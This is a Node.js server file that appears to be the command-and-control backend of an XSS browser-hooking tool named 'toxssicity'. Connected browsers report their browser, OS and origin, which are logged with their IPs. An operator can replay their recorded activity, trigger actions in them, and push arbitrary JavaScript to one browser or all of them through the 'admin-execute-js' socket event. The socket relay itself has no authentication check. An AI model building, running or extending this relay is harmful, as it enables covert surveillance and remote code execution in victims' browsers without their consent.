const express = require('express');
const https = require('https');
const fs = require('fs');
const { Server } = require('socket.io');
const session = require('express-session');
const path = require('path');
const sqlite3 = require('sqlite3').verbose();
const bcrypt = require('bcrypt');
const crypto = require('crypto');
const cors = require('cors');

const app = express();

app.use(cors({ origin: '*', methods: ['GET', 'POST'], credentials: true }));

const sslOptions = {
    key: fs.readFileSync('/usr/src/app/certs/server.key'),
    cert: fs.readFileSync('/usr/src/app/certs/server.crt')
};

const server = https.createServer(sslOptions, app);

const io = new Server(server, { 
    cors: { origin: '*', methods: ["GET", "POST"], credentials: true },
    allowEIO3: true
});

const db = new sqlite3.Database('./data/support.db', (err) => {
    if (err) console.error('[DB] Connection error:', err.message);
    else console.log('[DB] Connected to SQLite database.');
});

db.serialize(() => {
    // Admins table
    db.run(`CREATE TABLE IF NOT EXISTS users (
        id INTEGER PRIMARY KEY AUTOINCREMENT,
        username TEXT UNIQUE,
        password_hash TEXT
    )`);

    // NEW: Connection History table
    db.run(`CREATE TABLE IF NOT EXISTS history (
        id INTEGER PRIMARY KEY AUTOINCREMENT,
        socket_id TEXT,
        ip_address TEXT,
        browser TEXT,
        os TEXT,
        origin TEXT,
        connected_at DATETIME DEFAULT CURRENT_TIMESTAMP
    )`);

    db.get(`SELECT * FROM users WHERE username = 'admin'`, async (err, row) => {
        if (!row) {
            const rawPassword = crypto.randomBytes(24).toString('hex');
            const salt = await bcrypt.genSalt(10);
            const hash = await bcrypt.hash(rawPassword, salt);
            db.run(`INSERT INTO users (username, password_hash) VALUES (?, ?)`, ['admin', hash], (insertErr) => {
                if (!insertErr) {
                    console.log('\n======================================================');
                    console.log('🚨 SYSTEM INITIALIZATION 🚨');
                    console.log('Admin account created successfully.');
                    console.log(`USERNAME: admin`);
                    console.log(`PASSWORD: ${rawPassword}`);
                    console.log('Save this password! It will not be shown again.');
                    console.log('======================================================\n');
                }
            });
        }
    });
});

const sessionSecret =
    process.env.SESSION_SECRET || crypto.randomBytes(64).toString('hex');

if (!process.env.SESSION_SECRET) {
    console.warn('[AUTH] SESSION_SECRET is not configured. Sessions will reset after restart.');
}

app.use(session({
    name: 'toxssicity.sid',
    secret: sessionSecret,
    resave: false,
    saveUninitialized: false,
    rolling: true,
    cookie: {
        secure: true,
        httpOnly: true,
        sameSite: 'lax',
        maxAge: 8 * 60 * 60 * 1000
    }
}));

app.use(express.urlencoded({ extended: false, limit: '10kb' }));
app.use(express.json({ limit: '10kb' }));


const publicDir = path.join(__dirname, 'public');
const loginPage = path.join(publicDir, 'index.html');
const notFoundPage = path.join(publicDir, '404.html');

// Used to keep the password-check timing more consistent
// when a username does not exist.
const DUMMY_PASSWORD_HASH = bcrypt.hashSync(
    crypto.randomBytes(32).toString('hex'),
    10
);

// LOGIN PAGE
// Authenticated users go straight to the operator page.
app.get(['/', '/login', '/index.html'], (req, res) => {
    if (req.session && req.session.isAuthenticated) {
        return res.redirect('/operator');
    }

    res.sendFile(loginPage);
});

// LOGIN POST
app.post('/login', (req, res) => {
    const username =
        typeof req.body.username === 'string'
            ? req.body.username.trim()
            : '';

    const password =
        typeof req.body.password === 'string'
            ? req.body.password
            : '';

    if (!username || !password || username.length > 128 || password.length > 1024) {
        return res.redirect(303, '/login?error=invalid');
    }

    db.get(
        'SELECT * FROM users WHERE username = ?',
        [username],
        async (err, user) => {
            if (err) {
                console.error('[AUTH] Database error:', err.message);
                return res.redirect(303, '/login?error=server');
            }

            try {
                const hashToCheck = user
                    ? user.password_hash
                    : DUMMY_PASSWORD_HASH;

                const passwordMatches = await bcrypt.compare(
                    password,
                    hashToCheck
                );

                if (!user || !passwordMatches) {
                    return res.redirect(303, '/login?error=invalid');
                }

                // Regenerate the session after successful authentication.
                req.session.regenerate((sessionErr) => {
                    if (sessionErr) {
                        console.error('[AUTH] Session error:', sessionErr);
                        return res.redirect(303, '/login?error=server');
                    }

                    req.session.isAuthenticated = true;

                    req.session.save((saveErr) => {
                        if (saveErr) {
                            console.error('[AUTH] Session save error:', saveErr);
                            return res.redirect(303, '/login?error=server');
                        }

                        return res.redirect('/operator');
                    });
                });

            } catch (error) {
                console.error('[AUTH] Login error:', error);
                return res.redirect(303, '/login?error=server');
            }
        }
    );
});

// AUTHENTICATION MIDDLEWARE
function requireAuth(req, res, next) {
    if (req.session && req.session.isAuthenticated) {
        res.setHeader(
            'Cache-Control',
            'no-cache, private, no-store, must-revalidate'
        );
        res.setHeader('Pragma', 'no-cache');
        res.setHeader('Expires', '0');

        return next();
    }

    return res.redirect('/login');
}

// ==========================================
// TOXSSICITY MODULE LIBRARY
// ==========================================


const modulesDir = path.join(__dirname, 'modules');

function isValidModuleId(id) {
    return typeof id === 'string' &&
        /^[a-z0-9-]+$/.test(id);
}



function getModuleList() {
    console.log('[MODULES] Scanning directory:', modulesDir);

    if (!fs.existsSync(modulesDir)) {
        console.error('[MODULES] Directory does not exist:', modulesDir);
        return [];
    }

    const modules = [];
    const supportedTypes = ['text', 'number', 'boolean', 'select'];

    try {
        const categories = fs.readdirSync(modulesDir, {
            withFileTypes: true
        });

        for (const categoryEntry of categories) {
            if (!categoryEntry.isDirectory()) continue;

            const category = categoryEntry.name;
            const categoryPath = path.join(modulesDir, category);

            const moduleEntries = fs.readdirSync(categoryPath, {
                withFileTypes: true
            });

            for (const moduleEntry of moduleEntries) {
                if (!moduleEntry.isDirectory()) continue;

                const moduleId = moduleEntry.name;

                if (!isValidModuleId(moduleId)) {
                    console.warn('[MODULES] Invalid module ID:', moduleId);
                    continue;
                }

                const modulePath = path.join(categoryPath, moduleId);
                const configPath = path.join(modulePath, 'config.json');
                const scriptPath = path.join(modulePath, 'module.js');

                if (
                    !fs.existsSync(configPath) ||
                    !fs.existsSync(scriptPath)
                ) {
                    console.warn('[MODULES] Missing module files:', moduleId);
                    continue;
                }

                try {
                    const config = JSON.parse(
                        fs.readFileSync(configPath, 'utf8')
                    );

                    if (
                        typeof config.name !== 'string' ||
                        typeof config.description !== 'string' ||
                        typeof config.version !== 'string' ||
                        !Array.isArray(config.config)
                    ) {
                        console.warn('[MODULES] Invalid metadata:', moduleId);
                        continue;
                    }

                    if (
                        config.category !== undefined &&
                        config.category !== category
                    ) {
                        console.warn('[MODULES] Category mismatch:', moduleId);
                        continue;
                    }

                    const fieldNames = new Set();
                    let validConfig = true;

                    for (const field of config.config) {
                        if (
                            !field ||
                            typeof field.name !== 'string' ||
                            !/^[a-zA-Z][a-zA-Z0-9_]*$/.test(field.name) ||
                            fieldNames.has(field.name) ||
                            !supportedTypes.includes(field.type)
                        ) {
                            validConfig = false;
                            break;
                        }

                        fieldNames.add(field.name);

                        if (
                            field.type === 'select' &&
                            (
                                !Array.isArray(field.options) ||
                                field.options.length === 0 ||
                                !field.options.every(option =>
                                    option &&
                                    typeof option.value === 'string'
                                )
                            )
                        ) {
                            validConfig = false;
                            break;
                        }
                    }

                    if (!validConfig) {
                        console.warn(
                            '[MODULES] Invalid config fields:',
                            moduleId
                        );
                        continue;
                    }

                    // Read the original file for catalogue metadata.
                    const template = fs.readFileSync(
                        scriptPath,
                        'utf8'
                    );

                    modules.push({
                        id: moduleId,
                        category,
                        name: config.name,
                        description: config.description,
                        version: config.version,
                        config: config.config,
                        template
                    });

                    console.log(
                        '[MODULES] Discovered:',
                        category,
                        '/',
                        moduleId
                    );

                } catch (error) {
                    console.error(
                        '[MODULES] Could not read module:',
                        modulePath,
                        error.message
                    );
                }
            }
        }
    } catch (error) {
        console.error('[MODULES] Directory scan failed:', error);
    }

    console.log(`[MODULES] Total discovered: ${modules.length}`);

    return modules;
}


// List available modules.
app.get('/api/modules', requireAuth, (req, res) => {
    res.json({
        modules: getModuleList()
    });
});

function validateModuleConfig(definitions, suppliedValues) {
    if (
        !suppliedValues ||
        typeof suppliedValues !== 'object' ||
        Array.isArray(suppliedValues)
    ) {
        return {
            valid: false,
            error: 'Invalid configuration.'
        };
    }

    const allowedNames = new Set(
        definitions.map(field => field.name)
    );

    // Reject unexpected fields.
    for (const key of Object.keys(suppliedValues)) {
        if (!allowedNames.has(key)) {
            return {
                valid: false,
                error: `Unknown configuration field: ${key}`
            };
        }
    }

    const result = {};

    for (const field of definitions) {
        const value = suppliedValues[field.name];

        if (value === undefined) {
            if (field.required) {
                return {
                    valid: false,
                    error: `${field.label || field.name} is required.`
                };
            }

            if (field.default !== undefined) {
                result[field.name] = field.default;
            }

            continue;
        }

        switch (field.type) {
            case 'text': {
                if (typeof value !== 'string') {
                    return {
                        valid: false,
                        error: `${field.label} must be text.`
                    };
                }

                const maxLength = Number.isInteger(field.maxLength)
                    ? Math.min(field.maxLength, 1000)
                    : 200;

                if (value.length > maxLength) {
                    return {
                        valid: false,
                        error: `${field.label} is too long.`
                    };
                }

                if (field.required && !value.trim()) {
                    return {
                        valid: false,
                        error: `${field.label} is required.`
                    };
                }

                result[field.name] = value;
                break;
            }

            case 'number': {
                if (
                    typeof value !== 'number' ||
                    !Number.isFinite(value)
                ) {
                    return {
                        valid: false,
                        error: `${field.label} must be a number.`
                    };
                }

                if (field.min !== undefined && value < field.min) {
                    return {
                        valid: false,
                        error: `${field.label} is below its minimum.`
                    };
                }

                if (field.max !== undefined && value > field.max) {
                    return {
                        valid: false,
                        error: `${field.label} exceeds its maximum.`
                    };
                }

                result[field.name] = value;
                break;
            }

            case 'boolean': {
                if (typeof value !== 'boolean') {
                    return {
                        valid: false,
                        error: `${field.label} must be true or false.`
                    };
                }

                result[field.name] = value;
                break;
            }

            case 'select': {
                const options = Array.isArray(field.options)
                    ? field.options.map(option => option.value)
                    : [];

                if (!options.includes(value)) {
                    return {
                        valid: false,
                        error: `Invalid selection for ${field.label}.`
                    };
                }

                result[field.name] = value;
                break;
            }

            default:
                return {
                    valid: false,
                    error: `Unsupported field type: ${field.type}`
                };
        }
    }

    return {
        valid: true,
        values: result
    };
}

app.post(
    '/api/modules/:id/config',
    requireAuth,
    (req, res) => {
        const moduleId = req.params.id;

        if (!isValidModuleId(moduleId)) {
            return res.status(400).json({
                error: 'Invalid module ID.'
            });
        }

        const module = getModuleList().find(
            item => item.id === moduleId
        );

        if (!module) {
            return res.status(404).json({
                error: 'Module not found.'
            });
        }

        const validation = validateModuleConfig(
            module.config,
            req.body
        );

        if (!validation.valid) {
            return res.status(400).json({
                error: validation.error
            });
        }

        return res.json({
            success: true,
            module: {
                id: module.id,
                name: module.name,
                version: module.version
            },
            configuration: validation.values
        });
    }
);

// LOGOUT
app.get('/logout', (req, res) => {
    req.session.destroy((err) => {
        if (err) {
            console.error('[AUTH] Error destroying session:', err);
            return res.status(500).send('Error logging out.');
        }

        res.clearCookie('toxssicity.sid', {
            path: '/',
            secure: true,
            httpOnly: true,
            sameSite: 'lax'
        });

        return res.redirect('/?logout=1');
    });
});

// PROTECTED OPERATOR PAGE
app.get('/operator', requireAuth, (req, res) => {
    res.sendFile(
        path.join(__dirname, 'private', 'operator.html')
    );
});

// STATIC PUBLIC FILES
app.use(express.static(publicDir));

// CUSTOM 404 PAGE
app.use((req, res) => {
    res.status(404).sendFile(notFoundPage, (err) => {
        if (err && !res.headersSent) {
            res.status(404).send('404 - Page Not Found');
        }
    });
});

// GENERAL ERROR HANDLER
app.use((err, req, res, next) => {
    console.error('[HTTP] Unexpected error:', err);

    if (res.headersSent) {
        return next(err);
    }

    res.status(500).send('Internal Server Error');
});

// --- MULTI-USER STREAM RELAY ---
const activeClients = new Map();

io.on('connection', (socket) => {
    console.log(`[SYS] Clean connection pipeline opened: ${socket.id}`);

    socket.on('register-admin', () => {
        socket.join('admin_room');
        socket.emit('active-clients-list', Array.from(activeClients.values()));
    });

    socket.on('register-specs', (metadata) => {
        const clientData = { id: socket.id, browser: metadata.browser, os: metadata.os, origin: metadata.origin };
        activeClients.set(socket.id, clientData);
        socket.join(`room_${socket.id}`);
        io.to('admin_room').emit('active-clients-list', Array.from(activeClients.values()));

        // NEW: Log this connection to the database
        // We check 'x-forwarded-for' in case you are behind a reverse proxy or Docker
        const ip = socket.handshake.headers['x-forwarded-for'] || socket.handshake.address;
        db.run(`INSERT INTO history (socket_id, ip_address, browser, os, origin) VALUES (?, ?, ?, ?, ?)`, 
            [socket.id, ip, metadata.browser, metadata.os, metadata.origin]
        );
    });

    socket.on('watch-client', (targetClientId) => {
        if (socket.currentWatchingRoom) socket.leave(socket.currentWatchingRoom);
        const newRoom = `room_${targetClientId}`;
        socket.join(newRoom);
        socket.currentWatchingRoom = newRoom;
        io.to(targetClientId).emit('request-snapshot');
    });

    socket.on('record-event', (event) => socket.to(`room_${socket.id}`).emit('replay-event', event));
    socket.on('request-control', (targetClientId) => io.to(targetClientId).emit('control-requested'));
    socket.on('operator-action', (data) => io.to(data.targetClientId).emit('execute-action', data));
    socket.on('control-approved', () => socket.to(`room_${socket.id}`).emit('control-approved'));
    socket.on('control-denied', () => socket.to(`room_${socket.id}`).emit('control-denied'));


    socket.on('admin-execute-js', (data) => {
        // data contains: { targetClientId, code }
        if (data.targetClientId === 'all') {
            socket.broadcast.emit('execute-js', data.code);
        } else {
            io.to(data.targetClientId).emit('execute-js', data.code);
        }
    });

    socket.on('client-js-result', (resultData) => {
        // Pass the result from the target browser back to the Admin room
        io.to('admin_room').emit('admin-js-result', resultData);
    });

    // ... socket.on('disconnect', ...) ...

    // NEW: Fetch history for the admin panel
    socket.on('request-history', () => {
        // Fetch the 100 most recent connections
        db.all(`SELECT * FROM history ORDER BY connected_at DESC LIMIT 100`, [], (err, rows) => {
            if (!err) socket.emit('history-data', rows);
        });
    });

    socket.on('disconnect', () => {
        if (activeClients.has(socket.id)) {
            activeClients.delete(socket.id);
            io.to('admin_room').emit('active-clients-list', Array.from(activeClients.values()));
        }
    });
});

const PORT = 8443;
server.listen(PORT, '0.0.0.0', () => console.log(`[SYS] Relay active at 0.0.0.0:${PORT}`));
